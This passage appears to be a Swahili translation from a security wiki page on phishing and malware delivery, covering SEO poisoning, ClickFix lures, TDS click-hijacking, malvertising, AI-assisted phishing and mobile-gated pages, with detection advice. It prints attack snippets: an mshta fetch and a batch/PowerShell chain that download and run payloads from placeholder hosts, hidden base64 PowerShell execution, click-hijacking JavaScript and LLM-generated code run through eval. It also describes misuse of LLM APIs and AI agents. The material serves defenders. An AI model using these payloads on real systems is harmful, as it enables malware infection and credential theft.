## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>Udanganyifu kwa Wingi – Uchafuzi wa SEO na Kampeni za “ClickFix”
Vikundi vya wahalifu wa kawaida hufidia gharama za operesheni zinazohitaji umakini mkubwa kwa mashambulizi ya wingi yanayogeuza **injini za utafutaji na mitandao ya matangazo kuwa njia ya kusambaza mashambulizi**.<sup>[[6]](#references)</sup>

1. **Uchafuzi wa SEO / matangazo hasidi** husukuma matokeo bandia kama vile `chromium-update[.]site` hadi juu ya matangazo ya utafutaji.
2. Mhasiriwa hupakua **kipakiaji cha hatua ya kwanza** kidogo (mara nyingi JS/HTA/ISO).  Mifano iliyoonekana na Unit 42:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. Kipakiaji hutoa kwa siri vidakuzi vya kivinjari + hifadhidata za vitambulisho, kisha hupakua **kipakiaji fiche** kinachoamua – *kwa wakati halisi* – kama kitaweka:
   * RAT (k.m. AsyncRAT, RustDesk)
   * programu ya ukombozi / kifutaji data
   * kipengele cha kudumisha uwepo (ufunguo wa Run wa sajili + kazi iliyoratibiwa)

### <span class="translation-source-anchor" id="hardening-tips"></span>Vidokezo vya kuimarisha usalama
* Zuia vikoa vilivyosajiliwa hivi karibuni na utekeleze **uchujaji wa hali ya juu wa DNS / URL** kwenye *matangazo ya utafutaji* na pia barua pepe.
* Zuia usakinishaji wa programu kwa vifurushi vya MSI vilivyosainiwa / vya Duka pekee; kataza utekelezaji wa `HTA`, `ISO`, `VBS` kupitia sera.
* Fuatilia michakato tanzu ya vivinjari inayofungua visakinishi:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* Tafuta LOLBin ambazo hutumiwa vibaya mara kwa mara na vipakiaji vya hatua ya kwanza (k.m. `regsvr32`, `curl`, `mshta`).

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>Utekaji wa kubofya kitufe cha kupakua kwa makabidhiano ya TDS
Baadhi ya tovuti bandia za programu huacha `href` inayoonekana ya upakuaji ikielekeza kwenye URL **halisi** ya GitHub/toleo, lakini huteka **mwingiliano wa kwanza** wa mtumiaji kupitia JavaScript na kumwelekeza mwathiriwa kwenye mnyororo wa **Mfumo wa Usambazaji wa Trafiki (TDS)** badala yake.<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

Sifa kuu:
- Hook kwa kawaida huendeshwa katika **awamu ya kunasa** (`true`) kwenye `document`, kwa hiyo hutekelezwa kabla ya vidhibiti vya tovuti.
- Chrome mara nyingi hutumia `mousedown` badala ya `click` ili kuhusisha uelekezaji upya na **ishara halali ya mtumiaji** na kuboresha uwezo wa kupita vizuizi vya madirisha ibukizi.
- Baadhi ya matoleo hufungua mapema `about:blank` au kuunda mibofyo ya `<a target="_blank">` na baadaye tu kuweka URL ya TDS.
- Vikomo vya upande wa kivinjari kwa kawaida huhifadhiwa katika `localStorage`, kwa hiyo **mbofyo wa kwanza** unaweza kumfikisha mtumiaji kwenye programu hasidi, ilhali kuonyesha upya/kujaribu tena humrejesha kwenye kiungo kinachoonekana kuwa salama.
- TDS inaweza kuchuja kulingana na referrer, kikoa cha kuingilia, GEO, alama ya kipekee ya kivinjari/kifaa, ukaguzi wa VPN/kituo cha data, muktadha wa mbofyo na vihesabu vya kila kipindi, hivyo kufanya majaribio ya wachambuzi yasitoe matokeo yanayotabirika.

Mawazo kwa watetezi:
- Linganisha **href** `href` na lengwa **halisi** la uelekezaji linalozalishwa wakati wa kubofya.
- Tafuta vidhibiti vya `document.addEventListener(..., true)` vinavyoita `preventDefault()` na `stopImmediatePropagation()` pamoja, karibu na `window.open`, `about:blank` au mibofyo ya viungo iliyoundwa kisanii.
- Chukulia makundi ya vikoa vipya vilivyosajiliwa vya upakuaji wa programu ambavyo vyote hupakia hatua ileile ya CloudFront/JS kama muundo wa SEO yenye nia ovu/TDS wenye ishara kali.

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>ClickFix kutoka kurasa ghushi za uthibitishaji + upakuaji wa LOLBAS unaofanana na faili za kumbukumbu
Baadhi ya matawi ya TDS huishia kwenye ukurasa ghushi wa uthibitishaji (wa mtindo wa Cloudflare/IUAM) unaomwelekeza mwathiriwa kuendesha programu ya Windows inayoaminika kama vile:<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe` hutekeleza **HTA/VBScript iliyo mwanzoni mwa jibu**, hata kama URL inajifanya kuwa ya kumbukumbu ya `.7z`; data ya kumbukumbu iliyoongezwa inaweza kuwa chambo tupu.
- Hatua zinazofuata mara nyingi huendelea kupotosha kuhusu aina ya faili (`.rtf` kwa PowerShell, `.asar` kwa Python, ZIP zenye programu zilizofichwa kwa data ya ziada) kisha hubadili mbinu na kutumia **ramani ya PE kwa mikono / utekelezaji ndani ya kumbukumbu**.
- Ukijibu mojawapo ya misururu hii ya mashambulizi, hifadhi **trafiki ya mtandao + kumbukumbu kutoka kwa utekelezaji wa kwanza uliofanikiwa**: majaribio ya baadaye yanaweza kuonyesha tu njia salama ya kisakinishi/SFX au kushindwa kwa sababu utoaji wa payload/ufunguo ulihusishwa na kipindi cha awali cha TDS.

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>Mbinu za usambazaji wa DLL za ClickFix (sasisho ghushi la CERT)
* Chambo: nakala ya ushauri wa CERT ya kitaifa yenye kitufe cha **Sasisha** kinachoonyesha maagizo ya “kurekebisha” hatua kwa hatua. Waathiriwa huambiwa waendeshe faili ya batch inayopakua DLL na kuitekeleza kupitia `rundll32`.<sup>[[12]](#references)</sup>
* Msururu wa kawaida wa batch ulioonekana:
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` huweka payload kwenye `%TEMP%`, kusubiri kwa muda mfupi huficha mabadiliko ya muda wa mtandao, kisha `rundll32` huita sehemu ya kuingilia iliyotolewa nje (`notepad`).
* DLL hutuma ishara ya utambulisho wa mashine na kuulizia C2 kila baada ya dakika chache. Maelekezo ya mbali hutumwa kama **PowerShell iliyosimbwa kwa base64** , ambayo hutekelezwa kwa siri na kwa kupita sera:
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * Hii hudumisha unyumbufu wa C2 (seva inaweza kubadilisha kazi bila kusasisha DLL) na kuficha madirisha ya koni. Tafuta michakato ya PowerShell iliyoanzishwa na `rundll32.exe` inayotumia kwa pamoja `-WindowStyle Hidden` + `FromBase64String` + `Invoke-Expression`.
* Watetezi wanaweza kutafuta miito ya HTTP(S) ya kurudi ya muundo `...page.php?tynor=<COMPUTER>sss<USER>` na vipindi vya kuulizia vya dakika 5 baada ya DLL kupakiwa.

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>Matangazo hasidi yanayoanzishwa kwa kuonyeshwa kupitia RTB

Tofauti na matokeo ya utafutaji yaliyofadhiliwa ambayo yanahitaji mbofyo, tangazo la RTB linaweza kupakia JavaScript ya wahusika wengine wakati tangazo lake linaonyeshwa kwenye tovuti au programu. Citizen Lab iliona lebo za matangazo zikiita seva tofauti ya maamuzi pamoja na vitambulishi vya matangazo. Maonyesho mengi yalipokea jibu tupu; maonyesho yaliyochaguliwa yangeweza kupokea JavaScript. Kwa hiyo, jibu lisilo na madhara wakati wa kucheza tena halithibitishi kwamba kila mtazamaji alipokea maudhui yaleyale.<sup>[[14]](#references)</sup>

Huu ni **utaratibu wa uwasilishaji**, si unyonyaji wa udhaifu wenyewe: kutekeleza JavaScript katika muktadha wa uonyeshaji wa tangazo hakusakinishi spyware moja kwa moja. Unyonyaji wa udhaifu wa msingi wa kivinjari au mfumo wa uendeshaji haukufichuliwa, kwa hivyo onyesho la tangazo au ombi kwa seva ya maamuzi pekee si uthibitisho wa maambukizi. Kwa upande wa uhusishaji wa vitambulisho katika ulengaji wa RTB, tazama [Uundaji wa Muundo wa Vitisho na Utenganishaji wa Utambulisho](../../privacy/threat-modeling-and-identity-separation.md).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>Operesheni za Ulaghai wa Hadaa Zilizoboreshwa kwa AI
Washambuliaji sasa huunganisha **API za LLM na uigaji wa sauti** ili kuunda mitego iliyobinafsishwa kikamilifu na kuingiliana kwa wakati halisi.

| Tabaka | Mfano wa matumizi ya mhusika tishio |
|-------|-----------------------------|
|Uendeshaji otomatiki|Tengeneza na utume zaidi ya barua pepe / SMS 100,000 zenye maneno yaliyobadilishwa nasibu na viungo vya ufuatiliaji.|
|AI zalishi|Tengeneza barua pepe za *matumizi ya mara moja* zinazorejelea miunganisho na ununuzi wa umma na vicheshi vya ndani kutoka mitandao ya kijamii; tumia sauti bandia ya kina ya Mkurugenzi Mtendaji katika ulaghai wa kupigiwa simu tena.|
|AI inayotenda kwa uhuru|Sajili vikoa, kusanya taarifa za kijasusi za vyanzo huria na utunge barua pepe za hatua inayofuata kiotomatiki, mwathiriwa anapobofya lakini hawasilishi vitambulisho.|

**Ulinzi:**  
• Ongeza **mabango yanayobadilika** yanayoangazia ujumbe uliotumwa na mifumo ya kiotomatiki isiyoaminika (kupitia hitilafu za ARC/DKIM).  
• Tekeleza **misemo ya changamoto ya utambuzi wa sauti** kwa maombi ya simu yaliyo katika hatari kubwa.  
• Endelea kuiga mitego inayozalishwa na AI katika programu za uhamasishaji – violezo tuli vimepitwa na wakati.

Tazama pia – matumizi mabaya ya kuvinjari kwa uhuru kwa ajili ya ulaghai wa hadaa wa vitambulisho:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

Tazama pia – matumizi mabaya ya zana za CLI za ndani na MCP na mawakala wa AI (kwa ajili ya orodha ya siri na ugunduzi):

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>Uundaji wa JavaScript ya ulaghai wa hadaa wakati wa utekelezaji kwa usaidizi wa LLM (uzalishaji wa msimbo ndani ya kivinjari)

Washambuliaji wanaweza kusambaza HTML inayoonekana kutokuwa na madhara na **kuzalisha programu ya kuiba taarifa wakati wa utekelezaji** kwa kuiomba **API ya LLM inayoaminika** iandike JavaScript, kisha kuitekeleza ndani ya kivinjari (kwa mfano, `eval` au `<script>` inayobadilika).<sup>[[8]](#references)</sup>

1. **Kidokezo kama ufichaji:** ficha URL za kutoa data nje/stringi za Base64 ndani ya kidokezo; rekebisha maneno ili kukwepa vichujio vya usalama na kupunguza upotoshaji wa kubuni majibu.
2. **Simu ya API kutoka upande wa mteja:** ukurasa unapopakia, JS huwasiliana na LLM ya umma (Gemini/DeepSeek/n.k.) au proksi ya CDN; HTML tuli huwa na kidokezo/simu ya API pekee.
3. **Kusanya na utekeleze:** unganisha jibu na ulitekeleze (hubadilika kwa kila ziara):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **Hadaa/uchujaji wa data:** msimbo uliotengenezwa hubinafsisha chambo (kwa mfano, uchanganuzi wa tokeni za LogoKit) na kutuma taarifa za kuingia kwenye endpoint iliyofichwa kwenye kidokezo.

**Sifa za kukwepa utambuzi**
- Trafiki huelekezwa kwenye vikoa maarufu vya LLM au seva mbadala za CDN zinazoaminika; wakati mwingine kupitia WebSocket kuelekea seva ya nyuma.
- Hakuna payload tuli; JavaScript hasidi huwepo tu baada ya ukurasa kuonyeshwa.
- Uzalishaji usiotabirika hutengeneza programu za kuiba data **za kipekee** kwa kila kipindi.

**Mawazo ya utambuzi**
- Endesha sandbox zikiwa na JS; tia alama kwa **`eval` ya wakati wa utekelezaji/utengenezaji wa hati za script unaobadilika, unaotokana na majibu ya LLM**.
- Tafuta maombi ya POST kutoka sehemu ya mbele kwenda kwenye API za LLM, yanayofuatwa mara moja na `eval`/`Function` kwenye maandishi yaliyorejeshwa.
- Toa tahadhari kuhusu vikoa vya LLM visivyoidhinishwa katika trafiki ya mteja, pamoja na maombi ya POST ya baadaye ya taarifa za kuingia.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>Uchovu wa MFA / Aina ya Mashambulizi ya Push – Kulazimisha Kuweka Upya
Mbali na mashambulizi ya kawaida ya push, wahusika wanaweza tu **kulazimisha usajili mpya wa MFA** wakati wa simu ya dawati la usaidizi, na hivyo kubatilisha tokeni iliyopo ya mtumiaji. Ombi lolote la kuingia linalofuata huonekana halali kwa mwathiriwa.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

Fuatilia matukio ya AzureAD/AWS/Okta ambapo **`deleteMFA` + `addMFA`** hutokea **ndani ya dakika chache kutoka kwa IP ileile**.



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>Utekaji wa Ubao wa Kunakili / Udanganyifu wa Kubandika

Washambuliaji wanaweza kunakili kimyakimya amri hasidi kwenye ubao wa kunakili wa mwathiriwa kutoka kwenye ukurasa wa wavuti uliodukuliwa au wenye jina linalofanana kwa hila, kisha kumshawishi mtumiaji azibandike ndani ya **Win + R**, **Win + X** au dirisha la terminal, na kutekeleza msimbo wowote bila kupakua faili au kuwa na kiambatisho.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Ulaghai wa Simu za Mkononi na Usambazaji wa Programu Hasidi (Android na iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>Utekaji wa uunganishaji wa kifaa cha WhatsApp kupitia hadaa ya kijamii ya QR
* Ukurasa wa chambo (kwa mfano, “chaneli” ghushi ya wizara/CERT) huonyesha msimbo wa QR wa WhatsApp Web/Desktop na kumwelekeza mwathiriwa auchanganue, huku ukimuongeza mshambuliaji kimyakimya kama **kifaa kilichounganishwa**.<sup>[[12]](#references)</sup>
* Mshambuliaji hupata mara moja uwezo wa kuona mazungumzo/mawasiliano hadi kipindi hicho kiondolewe. Baadaye, waathiriwa wanaweza kuona arifa ya “kifaa kipya kimeunganishwa”; watetezi wanaweza kutafuta matukio yasiyotarajiwa ya uunganishaji wa vifaa muda mfupi baada ya kutembelea kurasa za QR zisizoaminika.

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>Hadaa inayolenga vifaa vya mkononi ili kukwepa programu za kutambaa
Wahusika wanazidi kuficha michakato yao ya hadaa nyuma ya ukaguzi rahisi wa kifaa, ili programu za kutambaa za kompyuta zisifike kwenye kurasa za mwisho. Muundo wa kawaida ni script ndogo inayokagua kama DOM inaweza kutumia mguso, kisha kutuma matokeo kwenye endpoint ya seva; wateja wasiotumia vifaa vya mkononi hupokea HTTP 500 (au ukurasa tupu), huku watumiaji wa simu za mkononi wakionyeshwa mchakato kamili.<sup>[[7]](#references)</sup>

Kijisehemu kidogo cha mteja (mantiki ya kawaida):

```html
<script src="/static/detect_device.js"></script>
```

Mantiki ya `detect_device.js` (iliyorahisishwa):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

Tabia ya seva inayoonekana mara nyingi:
- Huweka kidakuzi cha kipindi wakati wa upakiaji wa kwanza.
- Hupokea `POST /detect {"is_mobile":true|false}`.
- Hurejesha 500 (au nafasi ya kishikiliaji) kwa maombi ya GET yanayofuata wakati `is_mobile=false`; huwasilisha maudhui ya kuhadaa tu ikiwa `true`.

Mbinu za utafutaji na ugunduzi:
- Hoja ya urlscan: `filename:"detect_device.js" AND page.status:500`
- Data za telemetry ya wavuti: mfuatano wa `GET /static/detect_device.js` → `POST /detect` → HTTP 500 kwa vifaa visivyo vya simu; njia halali za waathiriwa wanaotumia simu hurejesha 200 pamoja na HTML/JS zinazofuata.
- Zuia au kagua kwa makini kurasa zinazoweka maudhui kutegemea tu `ontouchstart` au ukaguzi kama huo wa kifaa.

Vidokezo vya kujilinda:
- Endesha programu-tambazaji zikiwa na sifa bandia za vifaa vya simu na JS ikiwa imewashwa ili kufichua maudhui yaliyofichwa.
- Toa tahadhari kuhusu majibu ya 500 yanayotiliwa shaka baada ya `POST /detect` kwenye vikoa vilivyosajiliwa hivi karibuni.

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>Ukaguzi wa kamera unaodhibitiwa na seva katika usaili bandia

Tovuti bandia ya usaili inaweza kuwasilisha hitilafu ya kamera kama sababu ya kusakinisha kiendeshi kinachodaiwa kuwa halisi. Katika tovuti moja, kitufe cha Anza kilisoma `driverStatus` iliyotolewa na seva ya akaunti **kabla** ya kuita `navigator.mediaDevices.getUserMedia()`. Hali ilipokuwa sifuri, iliruka ombi la kamera, ikaonyesha hali ya ukaguzi kwa sekunde sita, kisha ikaonyesha hitilafu ya uoanifu. Ombi halisi la kamera lilifanywa kwa akaunti zilizoashiriwa kuwa zimesakinisha kiendeshi pekee. Video ilikuwa ya hiari, kwa hiyo hitilafu hiyo ilikuwa mtego, si sharti la kiufundi.<sup>[[15]](#references)</sup>

Hitilafu hiyo ilielekeza wagombea kwenye ukurasa wa “usanidi wa VS Code unaopendekezwa”. Ukurasa huo ulichagua upakuaji maalum kwa kila jukwaa kwa kutumia user agent ya kivinjari na kumwelekeza mgombea kuuendesha kwenye kompyuta yake; kisakinishi kilichopakuliwa kilipakua na kuendesha kipakiaji cha Node. Kufungua ukurasa wa kamera pekee hakukukiendesha. Mchakato huohuo wa kuajiri pia ulitoa mradi wa kufanya nyumbani wenye kichochezi tofauti cha [kichochezi cha programu-jalizi ya Tailwind wakati wa ujenzi](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kutengeneza Tofauti za Vikoa Zinazotumiwa Katika Ulaghai wa Hadaa (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [Kugundua Ulaghai wa Hadaa: Zana na Mbinu (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [Kuiba Sifa za Kuingia na Kukwepa 2FA kwa Kutumia noVNC (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [Kuiba vipindi na kukwepa 2FA kwa EvilnoVNC (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Jinsi ya Kusakinisha na Kusanidi DKIM kwa Postfix kwenye Debian Wheezy (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [Ripoti ya Kimataifa ya Majibu ya Matukio ya Unit 42 ya 2025 – Toleo la Uhandisi wa Kijamii](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Smishing ya Kimya – miundombinu ya ulaghai wa hadaa inayolenga simu na mbinu za ugunduzi (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [Mwelekeo Mpya wa Mashambulizi ya Kuunganisha Msimbo Wakati wa Uendeshaji: Kutumia LLM Kuzalisha JavaScript ya Ulaghai wa Hadaa kwa Wakati Halisi](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [Kujifanya Mtu Mwingine, Kuteka Mibofyo na TDS: Ndani ya Mfumo Ikolojia wa Usambazaji wa Programu hasidi](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Utekaji wa Windows.com kwa kubadili biti (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [Kutekwa kwa trafiki ya windows.com ya Microsoft kwa kubadili biti (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [Mapenzi? Kwa kweli: Programu bandia ya uchumba iliyotumiwa kama chambo katika kampeni ya ujasusi ya programu hasidi nchini Pakistan](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [Viashiria vya kuathiriwa (IoC) na sampuli za ESET GhostChat](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [Kufichua AdFection: Jinsi Discover-Tech Ilivyogeuza Matangazo Yanayolengwa Kuwa Mkondo wa Usambazaji wa Programu za Ujasusi za Kukodi Zinazohitaji Kutobofya](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [Utafiti wa Usalama wa JFrog - Mahojiano Yenye Kuambukiza - Mahojiano Moja Tu Kabla ya Kuambukizwa](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Utafiti wa Check Point - Si Kila Kinachomeremeta ni Dhahabu](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
